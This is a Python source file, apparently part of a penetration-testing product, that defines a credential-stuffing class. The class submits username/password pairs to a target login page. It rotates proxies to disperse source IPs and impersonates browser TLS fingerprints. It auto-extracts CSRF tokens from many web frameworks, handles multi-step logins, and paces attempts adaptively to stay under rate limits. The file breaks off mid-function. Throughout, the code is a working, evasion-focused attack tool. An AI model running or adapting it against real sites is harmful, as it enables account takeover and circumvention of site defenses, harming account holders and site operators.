import asyncio
import random
import re
import time
import uuid
from urllib.parse import urlparse

from curl_cffi.requests import AsyncSession


# ──────────────────────────────────────────────────────────────────────
# Universal CSRF / Anti-Forgery Token Patterns
# Covers: Django, Rails, Laravel, ASP.NET, Spring Security, Express/csurf,
#         WordPress, Symfony, CakePHP, Phoenix/Elixir, Play Framework,
#         Angular (cookie-to-header), generic csrf/xsrf/nonce patterns,
#         and JS-embedded tokens.
# ──────────────────────────────────────────────────────────────────────

# Hidden <input> field name patterns (case-insensitive)
CSRF_FIELD_NAMES = [
    # Django
    "csrfmiddlewaretoken",
    # Rails
    "authenticity_token",
    # Laravel
    "_token",
    # ASP.NET MVC / Razor
    "__RequestVerificationToken",
    # Spring Security
    "_csrf",
    # Express csurf
    "_csrf",
    # WordPress
    "_wpnonce", "_wp_nonce", "wp-nonce",
    # Symfony
    "_csrf_token", "csrf_token",
    # CakePHP
    "_csrfToken",
    # Phoenix / Elixir
    "_csrf_token",
    # Play Framework
    "csrfToken",
    # Generic / custom
    "csrf", "xsrf", "xsrf_token", "csrf-token", "xsrf-token",
    "anti-forgery-token", "antiforgery", "request_token",
    "form_token", "form_key",  # Magento
    "nonce", "security", "token",
]

# <meta> tag name/property patterns
CSRF_META_NAMES = [
    "csrf-token",       # Rails, Laravel
    "csrf-param",       # Rails (gives the param name, not the value)
    "_csrf",            # Spring
    "_csrf_header",     # Spring (gives header name)
    "csrf_token",       # Generic
    "xsrf-token",       # Generic
]

# Cookie names that carry CSRF tokens (cookie-to-header pattern)
CSRF_COOKIE_NAMES = [
    "XSRF-TOKEN",      # Angular default
    "csrftoken",        # Django
    "csrf_token",       # Generic
    "_csrf",            # Express
    "CSRF-TOKEN",       # Generic
    "XSRF_TOKEN",       # Variant
    "X-CSRF-TOKEN",     # Variant
    "laravel_token",    # Laravel (rare)
]

# Header names to send the cookie-extracted token in
CSRF_HEADER_MAP = {
    "XSRF-TOKEN":   "X-XSRF-TOKEN",    # Angular convention
    "csrftoken":    "X-CSRFToken",      # Django convention
    "csrf_token":   "X-CSRF-Token",     # Generic
    "_csrf":        "X-CSRF-Token",     # Express
    "CSRF-TOKEN":   "X-CSRF-Token",     # Generic
    "XSRF_TOKEN":   "X-XSRF-TOKEN",    # Variant
    "X-CSRF-TOKEN": "X-CSRF-TOKEN",     # Direct
}


# Signals that the target itself intervened, distinct from a plain wrong
# password -- treating these identically to a normal FAILED throws away the
# most useful thing a real pentester would report from a credential-stuffing
# run: whether the target's own defenses actually engaged.
LOCKOUT_KEYWORDS = [
    "account locked", "account is locked", "account has been locked",
    "temporarily locked", "temporarily blocked", "account suspended",
    "too many attempts", "too many failed attempts", "try again later",
    "locked out", "account disabled", "exceeded the maximum",
]
CAPTCHA_INDICATORS = [
    "captcha", "recaptcha", "h-captcha", "hcaptcha",
    "cf-turnstile", "turnstile", "g-recaptcha", "are you human",
]


class CredentialStuffer:
    #: Recognised attack_pattern values (Module 1 of the product spec calls
    #: for testing all four). 'fast_mode' (bool) is kept as a legacy alias
    #: for 'fast'/'slow' so existing callers that only set fast_mode keep
    #: working unchanged.
    VALID_PATTERNS = ("fast", "slow", "distributed", "adaptive")

    def __init__(self, config):
        self.config = config
        self.proxy_list = config.get('proxies', [])
        self.processed_count = 0
        self.fast_mode = config.get('fast_mode', False)
        self._proxy_index = 0

        requested_pattern = (config.get('attack_pattern') or '').strip().lower()
        if requested_pattern in self.VALID_PATTERNS:
            self.attack_pattern = requested_pattern
        else:
            self.attack_pattern = 'fast' if self.fast_mode else 'slow'
        # Starting point for 'adaptive' pacing; adjusted up/down at runtime
        # based on whether the target's responses look like it's actively
        # defending (429/403/5xx) or not.
        self._adaptive_delay = 2.0

        # Real defenses engaging mid-run are themselves a finding worth
        # reporting, and a reason to stop wasting attempts rather than
        # grinding through a wall that's already up. Per-username lockout
        # only rules that ONE account out (credential stuffing's whole
        # premise is testing many different accounts, so the others still
        # need testing); a CAPTCHA/challenge is normally a site-wide gate,
        # so it halts the whole run.
        self.locked_out_usernames = set()
        self.captcha_triggered = False

        # Known-wrong-credential baseline (status, final_url, body) captured
        # once at the start of run() -- see _capture_baseline(). None until
        # set, or if the capture attempt itself failed (fails OPEN: a missed
        # baseline does not block the existing keyword/URL signals below,
        # it just means this one extra guard isn't available this run).
        self._baseline = None

    def _compute_wait_time(self) -> float:
        """Per-attempt delay, shaped by self.attack_pattern."""
        if self.attack_pattern == 'fast':
            return abs(random.gauss(1, 0.3))
        if self.attack_pattern == 'slow':
            return abs(random.gauss(15, 3))
        if self.attack_pattern == 'distributed':
            if not self.proxy_list:
                # Can't honestly claim a distributed source-IP pattern with
                # no proxies configured — fall back to slow pacing rather
                # than silently pretending requests are coming from
                # multiple sources.
                return abs(random.gauss(15, 3))
            # Load is spread across proxy_list (round-robin per attempt, see
            # _attack_single), so each individual apparent source can move
            # faster than a single-IP "slow" attack while the aggregate
            # request rate still doesn't burst from one address.
            return abs(random.gauss(4, 1.5))
        if self.attack_pattern == 'adaptive':
            return abs(random.gauss(self._adaptive_delay, self._adaptive_delay * 0.2))
        return abs(random.gauss(15, 3))

    def _adapt_from_last_result(self):
        """After an attempt, widen/narrow the adaptive delay based on
        whether the target's response looked like an active defense
        (rate limiting / blocking / server strain) or a normal response."""
        if self.attack_pattern != 'adaptive' or not self.results:
            return
        last_status = self.results[-1].get('status')
        if last_status in (429, 403) or (isinstance(last_status, int) and last_status >= 500):
            self._adaptive_delay = min(self._adaptive_delay * 2.5, 30.0)
            print(f"    [Adaptive] Defense signal detected (HTTP {last_status}) — backing off to {self._adaptive_delay:.1f}s")
        else:
            self._adaptive_delay = max(self._adaptive_delay * 0.85, 0.8)

    async def run(self, credentials_chunk):
        self.is_running = True
        self.results = []

        # We try a few different "Masks" until one works with the tunnel
        # 'chrome110' is high-stealth, 'chrome101' is more compatible
        impersonate_profiles = ["chrome110", "chrome101", "safari15_5"]

        print(f"[*] Attack pattern: {self.attack_pattern}"
              f"{' (no proxies configured, distributed pacing unavailable)' if self.attack_pattern == 'distributed' and not self.proxy_list else ''}")

        await self._capture_baseline(impersonate_profiles[0])

        for user, pwd in credentials_chunk:
            if self.captcha_triggered:
                self.results.append({
                    "user": user, "pass": pwd, "status": None,
                    "time": 0, "result": "SKIPPED_CAPTCHA_ACTIVE",
                })
                continue
            if user in self.locked_out_usernames:
                print(f"[*] Skipping {user} -- already locked out earlier this run.")
                self.results.append({
                    "user": user, "pass": pwd, "status": None,
                    "time": 0, "result": "SKIPPED_ACCOUNT_LOCKED",
                })
                continue

            wait_time = self._compute_wait_time()
            print(f"[*] Throttling for safety ({self.attack_pattern}): {round(wait_time, 1)}s...")
            await asyncio.sleep(wait_time)

            success = False
            for profile in impersonate_profiles:
                if success:
                    break

                try:
                    async with AsyncSession(impersonate=profile) as s:
                        success = await self._attack_single(s, user, pwd, profile)
                except Exception as e:
                    if "WRONG_VERSION_NUMBER" in str(e) or "TLS" in str(e):
                        print(f"[!] Profile {profile} incompatible with tunnel. Trying next...")
                        continue
                    else:
                        print(f"[-] Connection Error: {str(e)[:50]}")
                        break

            self._adapt_from_last_result()

        self.is_running = False
        return self.results

    # ──────────────────────────────────────────────────────────────────
    # Universal CSRF Extraction Engine
    # ──────────────────────────────────────────────────────────────────

    async def _fetch_csrf_token(self, session, target, proxy):
        """
        Perform a GET on the target page and extract CSRF / anti-forgery
        tokens using every known strategy. Returns a tuple:
            (csrf_form_fields: dict, csrf_headers: dict)
        - csrf_form_fields  → merge into POST data
        - csrf_headers      → merge into POST headers
        """
        csrf_form_fields = {}
        csrf_headers = {}

        try:
            parsed = urlparse(target)
            origin = f"{parsed.scheme}://{parsed.netloc}"

            get_headers = {
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
                "Referer": origin + "/",
            }

            resp = await session.get(
                target, headers=get_headers, proxy=proxy, timeout=15,
                allow_redirects=True,
            )
            page_html = resp.text
            resp_headers = resp.headers
            cookies = resp.cookies if hasattr(resp, 'cookies') else {}

            # ── Strategy 1: Hidden <input> fields ────────────────────
            csrf_form_fields.update(
                self._extract_hidden_inputs(page_html)
            )

            # ── Strategy 2: <meta> tags ──────────────────────────────
            if not csrf_form_fields:
                meta_tokens = self._extract_meta_tokens(page_html)
                csrf_form_fields.update(meta_tokens.get("fields", {}))
                csrf_headers.update(meta_tokens.get("headers", {}))

            # ── Strategy 3: Cookie-to-header (Angular / Django) ──────
            cookie_csrf = self._extract_cookie_csrf(resp_headers, cookies)
            if cookie_csrf:
                csrf_headers.update(cookie_csrf)

            # ── Strategy 4: JS-embedded tokens ───────────────────────
            if not csrf_form_fields and not csrf_headers:
                js_tokens = self._extract_js_tokens(page_html)
                csrf_form_fields.update(js_tokens)

            # ── Strategy 5: Auto-detect ALL hidden inputs in the
            #    login form (catch non-standard field names) ──────────
            if not csrf_form_fields:
                form_hidden = self._extract_all_form_hidden_fields(page_html)
                csrf_form_fields.update(form_hidden)

            # ── Logging ──────────────────────────────────────────────
            if csrf_form_fields or csrf_headers:
                parts = []
                if csrf_form_fields:
                    parts.append(f"fields=[{', '.join(csrf_form_fields.keys())}]")
                if csrf_headers:
                    parts.append(f"headers=[{', '.join(csrf_headers.keys())}]")
                print(f"    [CSRF] Extracted: {' | '.join(parts)}")
            else:
                print("    [CSRF] No CSRF token found (may not be required)")

        except Exception as e:
            print(f"    [CSRF] Warning: Could not fetch CSRF token: {str(e)[:80]}")

        return csrf_form_fields, csrf_headers

    # ── Strategy 1: Hidden <input> fields ────────────────────────────

    def _extract_hidden_inputs(self, html):
        """
        Scan for hidden input fields whose name matches any known CSRF
        field name pattern.  Handles both name-before-value and
        value-before-name attribute ordering.
        """
        fields = {}
        # Build a single regex alternation from all known field names
        name_alt = "|".join(re.escape(n) for n in CSRF_FIELD_NAMES)
        # Pattern A: name="..." ... value="..."
        pat_a = re.compile(
            rf'<input[^>]*\bname=["\']({name_alt})["\'][^>]*\bvalue=["\']([^"\']*)["\']',
            re.IGNORECASE,
        )
        # Pattern B: value="..." ... name="..."
        pat_b = re.compile(
            rf'<input[^>]*\bvalue=["\']([^"\']*)["\'][^>]*\bname=["\']({name_alt})["\']',
            re.IGNORECASE,
        )

        for m in pat_a.finditer(html):
            fields[m.group(1)] = m.group(2)
        for m in pat_b.finditer(html):
            name, value = m.group(2), m.group(1)
            if name not in fields:
                fields[name] = value

        return fields

    # ── Strategy 2: <meta> tags ──────────────────────────────────────

    def _extract_meta_tokens(self, html):
        """
        Extract CSRF info from <meta> tags.  Rails and Spring sometimes
        use a pair: csrf-param (field name) + csrf-token (value), or
        _csrf_header (header name) + _csrf (value).
        """
        result = {"fields": {}, "headers": {}}
        meta_values = {}

        for meta_name in CSRF_META_NAMES:
            # name="..." content="..."
            pat_nc = re.compile(
                rf'<meta[^>]*\bname=["\']({re.escape(meta_name)})["\'][^>]*\bcontent=["\']([^"\']+)["\']',
                re.IGNORECASE,
            )
            # content="..." name="..."
            pat_cn = re.compile(
                rf'<meta[^>]*\bcontent=["\']([^"\']+)["\'][^>]*\bname=["\']({re.escape(meta_name)})["\']',
                re.IGNORECASE,
            )
            m = pat_nc.search(html) or pat_cn.search(html)
            if m:
                # Normalise group order: (meta_name, value)
                if m.lastindex == 2:
                    groups = (m.group(1), m.group(2))
                    if groups[0].lower() == meta_name.lower():
                        meta_values[meta_name] = groups[1]
                    else:
                        meta_values[meta_name] = groups[0]

        # Resolve Rails-style csrf-param + csrf-token pair
        param_name = meta_values.get("csrf-param")
        token_value = meta_values.get("csrf-token")
        if token_value:
            field_name = param_name or "authenticity_token"
            result["fields"][field_name] = token_value

        # Resolve Spring-style _csrf_header + _csrf pair
        header_name = meta_values.get("_csrf_header")
        csrf_value = meta_values.get("_csrf")
        if csrf_value:
            if header_name:
                result["headers"][header_name] = csrf_value
            else:
                result["fields"]["_csrf"] = csrf_value

        # Generic: any remaining meta values not yet consumed
        consumed = {"csrf-param", "_csrf_header"}
        for name, value in meta_values.items():
            if name not in consumed and name not in result["fields"]:
                result["fields"][name] = value

        return result

    # ── Strategy 3: Cookie-to-header ─────────────────────────────────

    def _extract_cookie_csrf(self, resp_headers, cookies):
        """
        Some frameworks (Angular, Django) set a CSRF token in a cookie
        and expect the client to echo it back in a custom header.
        """
        csrf_headers = {}

        # Check cookies object first
        if cookies:
            for cookie_name in CSRF_COOKIE_NAMES:
                value = None
                if hasattr(cookies, 'get'):
                    value = cookies.get(cookie_name)
                if value:
                    header = CSRF_HEADER_MAP.get(cookie_name, "X-CSRF-Token")
                    csrf_headers[header] = value

        # Fallback: parse Set-Cookie header manually
        if not csrf_headers:
            set_cookie = resp_headers.get("set-cookie", "")
            if set_cookie:
                for cookie_name in CSRF_COOKIE_NAMES:
                    pat = re.compile(
                        rf'{re.escape(cookie_name)}=([^;]+)',
                        re.IGNORECASE,
                    )
                    m = pat.search(set_cookie)
                    if m:
                        header = CSRF_HEADER_MAP.get(cookie_name, "X-CSRF-Token")
                        csrf_headers[header] = m.group(1)

        return csrf_headers

    # ── Strategy 4: JS-embedded tokens ───────────────────────────────

    def _extract_js_tokens(self, html):
        """
        Some SPAs / server-rendered pages embed the CSRF token directly
        in JavaScript, e.g.:
            var csrfToken = "abc123";
            window.__CSRF__ = 'abc123';
            csrf_token: "abc123"
        """
        fields = {}
        js_patterns = [
            # var csrfToken = "..."  or  let csrf_token = '...'
            re.compile(
                r'''(?:var|let|const)\s+(csrf[A-Za-z_]*)\s*=\s*["\']([^"\']{8,})["\']''',
                re.IGNORECASE,
            ),
            # { csrfToken: "..." }  or  "csrf_token": "..."
            re.compile(
                r'''["\']?(csrf[A-Za-z_]*)["\']?\s*[:=]\s*["\']([^"\']{8,})["\']''',
                re.IGNORECASE,
            ),
            # window.__CSRF__ = "..."  or  __XSRF_TOKEN__ = "..."
            re.compile(
                r'''(?:window\.)?__([A-Z_]*(?:CSRF|XSRF)[A-Z_]*)__?\s*=\s*["\']([^"\']{8,})["\']''',
                re.IGNORECASE,
            ),
            # Anti-forgery / antiforgery patterns
            re.compile(
                r'''["\']?(anti[_-]?forgery[A-Za-z_]*)["\']?\s*[:=]\s*["\']([^"\']{8,})["\']''',
                re.IGNORECASE,
            ),
        ]

        for pat in js_patterns:
            m = pat.search(html)
            if m:
                key = m.group(1)
                value = m.group(2)
                # Normalise key to a form-friendly name
                norm_key = re.sub(r'[A-Z]', lambda x: '_' + x.group().lower(), key)
                norm_key = norm_key.strip('_').lower()
                if norm_key not in fields:
                    fields[norm_key] = value

        return fields

    # ── Strategy 5: Auto-detect ALL hidden fields in the form ────────

    def _extract_all_form_hidden_fields(self, html):
        """
        Last-resort fallback: Extract ALL hidden input fields from the
        first <form> on the page (excluding username/password fields).
        This catches completely non-standard or site-specific token names.
        """
        fields = {}
        # Locate the first form
        form_match = re.search(r'<form[^>]*>(.*?)</form>', html, re.DOTALL | re.IGNORECASE)
        if not form_match:
            return fields

        form_html = form_match.group(1)

        # Find all hidden inputs
        hidden_pattern = re.compile(
            r'<input[^>]*\btype=["\']hidden["\'][^>]*>',
            re.IGNORECASE,
        )
        name_pattern = re.compile(r'\bname=["\']([^"\']+)["\']', re.IGNORECASE)
        value_pattern = re.compile(r'\bvalue=["\']([^"\']*)["\']', re.IGNORECASE)

        # Fields to skip (these are credential fields, not tokens)
        u_f = self.config['fields'].get('username_field', 'username')
        p_f = self.config['fields'].get('password_field', 'password')
        skip = {u_f.lower(), p_f.lower(), 'username', 'password', 'email',
                'user', 'pass', 'login', 'submit'}

        for inp_match in hidden_pattern.finditer(form_html):
            inp_tag = inp_match.group(0)
            n = name_pattern.search(inp_tag)
            v = value_pattern.search(inp_tag)
            if n and v:
                name = n.group(1)
                value = v.group(1)
                if name.lower() not in skip and value:
                    fields[name] = value

        return fields

    # ──────────────────────────────────────────────────────────────────
    # Intelligent Form Parsing
    # ──────────────────────────────────────────────────────────────────

    def _parse_form_info(self, html):
        """
        Parse the first <form> on the page and return a dict describing it:
        {
            "action":          str   – form action URL (or None),
            "method":          str   – "POST" / "GET",
            "hidden_fields":   dict  – {name: value} for all hidden inputs,
            "visible_fields":  list  – names of visible (non-hidden) inputs,
            "has_username":    bool  – does a username-like field exist?,
            "has_password":    bool  – does a password-type field exist?,
            "username_field":  str|None – detected username field name,
            "password_field":  str|None – detected password field name,
        }
        """
        info = {
            "action": None, "method": "POST",
            "hidden_fields": {}, "visible_fields": [],
            "has_username": False, "has_password": False,
            "username_field": None, "password_field": None,
        }

        # Locate the first login-like form (prefer forms with password or
        # with "login" in class/action; fall back to the first form)
        form_patterns = [
            re.compile(r'<form[^>]*class=["\'][^"\']*login[^"\']*["\'][^>]*>(.*?)</form>', re.DOTALL | re.IGNORECASE),
            re.compile(r'<form[^>]*action=["\'][^"\']*login[^"\']*["\'][^>]*>(.*?)</form>', re.DOTALL | re.IGNORECASE),
            re.compile(r'<form[^>]*>(.*?)</form>', re.DOTALL | re.IGNORECASE),
        ]

        form_tag = None
        form_html = None
        for pat in form_patterns:
            m = pat.search(html)
            if m:
                form_html = m.group(1)
                # Capture the opening <form ...> tag for action/method
                start = html.rfind('<form', 0, m.start(1))
                end = html.find('>', start) + 1
                form_tag = html[start:end]
                break

        if not form_html:
            return info

        # Extract action and method from the opening tag
        action_m = re.search(r'\baction=["\']([^"\']*)["\']', form_tag, re.IGNORECASE)
        method_m = re.search(r'\bmethod=["\']([^"\']*)["\']', form_tag, re.IGNORECASE)
        if action_m:
            info["action"] = action_m.group(1)
        if method_m:
            info["method"] = method_m.group(1).upper()

        # Parse all <input> elements inside the form
        input_pattern = re.compile(r'<input[^>]*>', re.IGNORECASE)
        name_pat = re.compile(r'\bname=["\']([^"\']+)["\']', re.IGNORECASE)
        value_pat = re.compile(r'\bvalue=["\']([^"\']*)["\']', re.IGNORECASE)
        type_pat = re.compile(r'\btype=["\']?([^\s"\'>/]+)', re.IGNORECASE)

        # Common username field names / types for detection
        username_names = {"username", "user", "email", "login", "userid",
                          "user_id", "user_name", "uname", "account",
                          "identity", "phone", "mobile"}
        username_types = {"username", "email", "text", "tel"}

        for inp_m in input_pattern.finditer(form_html):
            tag = inp_m.group(0)
            n = name_pat.search(tag)
            v = value_pat.search(tag)
            t = type_pat.search(tag)

            field_name = n.group(1) if n else None
            field_value = v.group(1) if v else ""
            field_type = (t.group(1).lower() if t else "text")

            if not field_name:
                continue

            if field_type == "hidden":
                info["hidden_fields"][field_name] = field_value
            elif field_type == "password":
                info["has_password"] = True
                info["password_field"] = field_name
                info["visible_fields"].append(field_name)
            elif field_type in ("submit", "button", "image"):
                continue  # Skip submit buttons
            else:
                info["visible_fields"].append(field_name)
                # Detect username field by name or type
                if (field_name.lower() in username_names
                        or field_type in username_types):
                    info["has_username"] = True
                    info["username_field"] = field_name

        # If we found visible fields but didn't tag one as username,
        # assume the first non-password visible field is the username
        if not info["has_username"] and info["visible_fields"]:
            for vf in info["visible_fields"]:
                if vf != info.get("password_field"):
                    info["has_username"] = True
                    info["username_field"] = vf
                    break

        return info

    def _extract_csrf_from_html(self, html):
        """
        Extract CSRF tokens from arbitrary HTML using all strategies.
        Returns (form_fields_dict, headers_dict) — same contract as
        _fetch_csrf_token but synchronous / no network call.
        """
        csrf_form_fields = {}
        csrf_headers = {}

        # Strategy 1: Known hidden input names
        csrf_form_fields.update(self._extract_hidden_inputs(html))

        # Strategy 2: <meta> tags
        if not csrf_form_fields:
            meta = self._extract_meta_tokens(html)
            csrf_form_fields.update(meta.get("fields", {}))
            csrf_headers.update(meta.get("headers", {}))

        # Strategy 4: JS-embedded tokens
        if not csrf_form_fields and not csrf_headers:
            csrf_form_fields.update(self._extract_js_tokens(html))

        # Strategy 5: Fallback — all hidden fields in first form
        if not csrf_form_fields:
            csrf_form_fields.update(self._extract_all_form_hidden_fields(html))

        return csrf_form_fields, csrf_headers

    def _build_step_headers(self, origin, extra_csrf_headers=None):
        """Build a standard set of POST headers for a login step."""
        headers = {
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": origin,
            "Referer": origin + "/",
        }
        if extra_csrf_headers:
            headers.update(extra_csrf_headers)
        return headers

    async def _capture_baseline(self, profile_name):
        """
        Fires one login attempt with a definitely-wrong, never-real
        username/password pair through the exact same request path
        (CSRF extraction, single/multi-step flow detection) every real
        attempt uses, and records its (status, final_url, body) as
        self._baseline. _attack_single's evaluation then requires a
        keyword-based success match to also DIVERGE from this baseline --
        without it, keyword_success alone trusts a static word list with
        no per-target ground truth for what THIS site's genuine failure
        response actually looks like (moved_off_login_url is a separate,
        already-strong signal and isn't gated by this).

        Deliberately fails OPEN, not closed: unlike rainbow_tester.py (whose
        success evaluation depends entirely on its baseline), credential
        stuffing's moved_off_login_url signal is independently strong, so a
        failed baseline capture here should just mean this one extra guard
        is unavailable this run, not that the whole campaign aborts.
        """
        random_user = f"dbas-baseline-{uuid.uuid4().hex[:10]}"
        random_pass = uuid.uuid4().hex
        try:
            async with AsyncSession(impersonate=profile_name) as s:
                await self._attack_single(s, random_user, random_pass, profile_name, is_baseline=True)
        except Exception as e:
            print(f"    [Baseline] Could not establish a known-wrong-credential baseline: "
                  f"{str(e)[:80]} -- keyword-based success detection proceeds without it.")

    # ──────────────────────────────────────────────────────────────────
    # Core Attack Logic — Adaptive Multi-Step Login Engine
    # ──────────────────────────────────────────────────────────────────

    async def _attack_single(self, session, user, pwd, profile_name, is_baseline=False):
        target = self.config['target_url']
        u_f = self.config['fields']['username_field']
        p_f = self.config['fields']['password_field']

        parsed = urlparse(target)
        origin = f"{parsed.scheme}://{parsed.netloc}"

        # Use round-robin proxy rotation if proxies are available
        if self.proxy_list:
            current_proxy = self.proxy_list[self._proxy_index % len(self.proxy_list)]
            self._proxy_index += 1
        else:
            current_proxy = None

        start_ts = time.time()

        # ── Step 0: GET the login page to introspect the form ────────
        get_headers = {
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Referer": origin + "/",
        }
        try:
            page_resp = await session.get(
                target, headers=get_headers, proxy=current_proxy,
                timeout=15, allow_redirects=True,
            )
            page_html = page_resp.text
        except Exception as e:
            print(f"    [Login] Could not fetch login page: {str(e)[:60]}")
            return False

        # Parse the form to understand its structure
        form_info = self._parse_form_info(page_html)

        # Extract CSRF from the page (all strategies)
        csrf_fields, csrf_headers = self._extract_csrf_from_html(page_html)

        # Also check for cookie-based CSRF
        resp_headers = page_resp.headers
        cookies = page_resp.cookies if hasattr(page_resp, 'cookies') else {}
        cookie_csrf = self._extract_cookie_csrf(resp_headers, cookies)
        if cookie_csrf:
            csrf_headers.update(cookie_csrf)

        if csrf_fields or csrf_headers:
            parts = []
            if csrf_fields:
                parts.append(f"fields=[{', '.join(csrf_fields.keys())}]")
            if csrf_headers:
                parts.append(f"headers=[{', '.join(csrf_headers.keys())}]")
            print(f"    [CSRF] Extracted: {' | '.join(parts)}")

        # ── Determine login flow type ────────────────────────────────
        has_user_field = form_info["has_username"]
        has_pass_field = form_info["has_password"]

        # Resolve the form's action URL (might be relative)
        form_action = form_info.get("action") or target
        from urllib.parse import urljoin
        form_action = urljoin(target, form_action)

        if has_user_field and has_pass_field:
            # ════════════════════════════════════════════════════════
            # SINGLE-STEP LOGIN: Both username & password on one page
            # ════════════════════════════════════════════════════════
            payload = {}
            payload.update(csrf_fields)
            # Also include any non-CSRF hidden fields (e.g. "remember_me")
            for k, v in form_info["hidden_fields"].items():
                if k not in payload:
                    payload[k] = v
            payload[form_info["username_field"] or u_f] = user
            payload[form_info["password_field"] or p_f] = pwd

            headers = self._build_step_headers(origin, csrf_headers)
            resp = await session.post(
                form_action, data=payload, headers=headers,
                proxy=current_proxy, timeout=20,
            )

        elif has_user_field and not has_pass_field:
            # ════════════════════════════════════════════════════════
            # MULTI-STEP LOGIN: Username first, then password
            # ════════════════════════════════════════════════════════
            print(f"    [Login] Multi-step flow detected → submitting username first")

            # ── Step 1: Submit username ──────────────────────────────
            step1_payload = {}
            step1_payload.update(csrf_fields)
            for k, v in form_info["hidden_fields"].items():
                if k not in step1_payload:
                    step1_payload[k] = v
            step1_payload[form_info["username_field"] or u_f] = user

            headers = self._build_step_headers(origin, csrf_headers)
            step1_resp = await session.post(
                form_action, data=step1_payload, headers=headers,
                proxy=current_proxy, timeout=20,
            )

            # If step 1 gave a redirect, follow it
            step2_url = form_action
            if step1_resp.status_code in (301, 302, 303, 307, 308):
                location = step1_resp.headers.get("location", "")
                if location:
                    from urllib.parse import urljoin
                    step2_url = urljoin(form_action, location)
                    # GET the redirected page
                    step1_resp = await session.get(
                        step2_url, headers=get_headers,
                        proxy=current_proxy, timeout=15,
                    )

            step2_html = step1_resp.text

            # If step 1 returned a server error, fall back to
            # single-step as the multi-step detection may be wrong
            if step1_resp.status_code >= 500:
                print(f"    [Login] Step 1 got {step1_resp.status_code}, "
                      f"retrying as single-step...")
                # Re-GET the page for a fresh CSRF token
                page_resp2 = await session.get(
                    target, headers=get_headers, proxy=current_proxy,
                    timeout=15, allow_redirects=True,
                )
                csrf2, csrfh2 = self._extract_csrf_from_html(page_resp2.text)
                fi2 = self._parse_form_info(page_resp2.text)
                fallback_payload = {}
                fallback_payload.update(csrf2)
                for k, v in fi2["hidden_fields"].items():
                    if k not in fallback_payload:
                        fallback_payload[k] = v
                fallback_payload[u_f] = user
                fallback_payload[p_f] = pwd
                headers2 = self._build_step_headers(origin, csrfh2)
                resp = await session.post(
                    form_action, data=fallback_payload, headers=headers2,
                    proxy=current_proxy, timeout=20,
                )
            else:
                # ── Step 2: Parse the password page ──────────────────
                form_info2 = self._parse_form_info(step2_html)
                csrf_fields2, csrf_headers2 = self._extract_csrf_from_html(step2_html)

                # Check for cookie-based CSRF from step 1 response
                if hasattr(step1_resp, 'cookies') and step1_resp.cookies:
                    cookie_csrf2 = self._extract_cookie_csrf(
                        step1_resp.headers, step1_resp.cookies
                    )
                    if cookie_csrf2:
                        csrf_headers2.update(cookie_csrf2)

                # Resolve step 2 action URL
                step2_action = form_info2.get("action") or step2_url
                from urllib.parse import urljoin
                step2_action = urljoin(step2_url, step2_action)

                # Build step 2 payload
                step2_payload = {}
                step2_payload.update(csrf_fields2)
                for k, v in form_info2["hidden_fields"].items():
                    if k not in step2_payload:
                        step2_payload[k] = v

                # Some sites carry the username as a hidden field in
                # step 2; if not, inject it
                has_user_in_hidden = any(
                    v.lower() == user.lower()
                    for v in form_info2["hidden_fields"].values()
                )
                if not has_user_in_hidden:
                    step2_payload[form_info2.get("username_field") or u_f] = user

                step2_payload[form_info2.get("password_field") or p_f] = pwd

                if csrf_fields2:
                    print(f"    [CSRF] Step 2 token: "
                          f"fields=[{', '.join(csrf_fields2.keys())}]")

                headers2 = self._build_step_headers(origin, csrf_headers2)
                resp = await session.post(
                    step2_action, data=step2_payload, headers=headers2,
                    proxy=current_proxy, timeout=20,
                )

        elif has_pass_field and not has_user_field:
            # ════════════════════════════════════════════════════════
            # PASSWORD-ONLY PAGE (e.g. we landed on step 2 directly)
            # ════════════════════════════════════════════════════════
            print(f"    [Login] Password-only page detected")
            payload = {}
            payload.update(csrf_fields)
            for k, v in form_info["hidden_fields"].items():
                if k not in payload:
                    payload[k] = v
            payload[form_info["password_field"] or p_f] = pwd
            # Try adding username in case the server wants it
            payload[u_f] = user

            headers = self._build_step_headers(origin, csrf_headers)
            resp = await session.post(
                form_action, data=payload, headers=headers,
                proxy=current_proxy, timeout=20,
            )

        else:
            # ════════════════════════════════════════════════════════
            # NO RECOGNISED FORM — brute force with configured fields
            # ════════════════════════════════════════════════════════
            print(f"    [Login] No standard form detected, using configured field names")
            payload = {}
            payload.update(csrf_fields)
            payload[u_f] = user
            payload[p_f] = pwd

            headers = self._build_step_headers(origin, csrf_headers)
            resp = await session.post(
                target, data=payload, headers=headers,
                proxy=current_proxy, timeout=20,
            )

        # ── Evaluate result ──────────────────────────────────────────
        status = resp.status_code
        took = round((time.time() - start_ts) * 1000, 2)
        response_text = resp.text.lower()

        if is_baseline:
            # Just capture the shape of a known-wrong credential's response
            # and stop -- deliberately skips the 429/CAPTCHA/lockout state
            # changes below (self.captcha_triggered, locked_out_usernames)
            # and never appends to self.results, so a baseline probe never
            # affects the real campaign's pacing, halt conditions, or
            # result count.
            final_url = (getattr(resp, "url", "") or "").lower()
            self._baseline = {"status": status, "final_url": final_url, "text": response_text}
            return True

        if status == 429:
            print("[🛡️] RATE LIMIT HIT. Cooling down...")
            # Record this attempt (status included) so pacing logic — in
            # particular the 'adaptive' attack pattern's backoff, see
            # _adapt_from_last_result() — can actually see that a 429
            # happened. Previously this returned before the results.append()
            # below, so a 429 was invisible to everything except this
            # hardcoded 60s sleep.
            took = round((time.time() - start_ts) * 1000, 2)
            self.results.append({
                "user": user, "pass": pwd, "status": status,
                "time": took, "result": "RATE_LIMITED",
            })
            await asyncio.sleep(60)
            return False

        # A CAPTCHA/challenge or an explicit account-lockout message is
        # the target's defenses actively engaging -- a materially different,
        # more useful result than a plain wrong-password FAILED, and reason
        # to stop wasting attempts against a wall that's already up rather
        # than grinding through it and reporting nothing but noise.
        if any(c in response_text for c in CAPTCHA_INDICATORS):
            print(f"[*] [TRY] {user:15} | CAPTCHA_BLOCKED ({status}) | Mask: {profile_name} -- "
                  f"CAPTCHA/challenge detected, halting remaining attempts (site-wide defense).")
            self.results.append({
                "user": user, "pass": pwd, "status": status,
                "time": round((time.time() - start_ts) * 1000, 2), "result": "CAPTCHA_BLOCKED",
            })
            self.captcha_triggered = True
